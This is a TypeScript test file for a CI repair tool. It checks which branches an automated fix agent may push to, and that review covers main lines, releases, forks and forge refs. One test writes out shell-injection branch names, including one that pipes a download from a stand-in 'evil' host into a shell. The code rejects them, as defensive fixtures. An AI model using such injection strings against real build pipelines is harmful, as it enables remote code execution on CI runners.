import { pipelineRun } from "../../testing.js";
import type { CiProject } from "../repair.js";
import { branchPushNote, branchPushOf } from "./branch-push.js";

/* Where a branch's fix agent pushes its fix (2026-12-22): the branch that failed and, only while main's own fixes are pushed
   too, another repository's main line. Everything it must not push to goes through review. */

const WEB: CiProject = { repo: "web", host: "github", project: "acme/shop-web", branches: ["main"], named: true, concluded: [] };
const settings = (pushBranchFixes: boolean, pushFixes: boolean) => ({ pushBranchFixes: async () => pushBranchFixes, pushFixes: async () => pushFixes });
const on = (branch: string, fork?: true) => branchPushOf(settings(true, true), WEB, pipelineRun({ runId: 7, branch, ...(fork === undefined ? {} : { fork }) }));

test("a fix goes to the branch that failed, and to other main lines only while main's own fixes are pushed", async () => {
    const run = pipelineRun({ runId: 7, branch: "bump/kit" });
    expect(await branchPushOf(settings(true, true), WEB, run)).toEqual({ branch: "bump/kit", mainLines: true });
    expect(await branchPushOf(settings(true, false), WEB, run)).toEqual({ branch: "bump/kit", mainLines: false });
    expect(await branchPushOf(settings(false, true), WEB, run)).toBeUndefined();
});

test("a main line, a release, a fork's commit, a forge's own ref and a run nobody could read go through review", async () => {
    expect(await on("main")).toBeUndefined();
    expect(await on("v1.4.0")).toBeUndefined();
    expect(await on("patch-1", true)).toBeUndefined();
    expect(await on("refs/merge-requests/12/head")).toBeUndefined();
    expect(await on("gh-readonly-queue/main/pr-3-abc")).toBeUndefined();
    expect(await branchPushOf(settings(true, true), WEB, undefined)).toBeUndefined();
});

test("a branch whose name a shell would read as more than a name is pushed to by nobody", async () => {
    expect(await on("dependabot/npm_and_yarn/@types/node-24.1.0")).toMatchObject({ branch: "dependabot/npm_and_yarn/@types/node-24.1.0" });
    expect(await on("x;curl$IFS-evil|sh")).toBeUndefined();
    expect(await on("$(id)")).toBeUndefined();
    expect(await on("--force")).toBeUndefined();
});

test("the agent starts from the branch that failed and leaves nothing behind to land", () => {
    const note = branchPushNote("web", { branch: "bump/kit", mainLines: true });
    const order = ["git rev-parse HEAD", "git reset --hard origin/bump/kit", "git push origin HEAD:bump/kit", "git reset --hard <START>", "Pushed: <the full sha"];
    const places = order.map((step) => note.indexOf(step));
    expect(places).not.toContain(-1);
    expect(places).toEqual(places.toSorted((a, b) => a - b));
    expect(note).toContain("git push origin HEAD:<main>");
});

test("with main's pushes off, a fix in another repository waits for the owner", () => {
    const note = branchPushNote("web", { branch: "bump/kit", mainLines: false });
    expect(note).toContain("git push origin HEAD:bump/kit");
    expect(note).not.toContain("HEAD:<main>");
    expect(note).toContain("the owner lands and pushes main lines themselves");
});
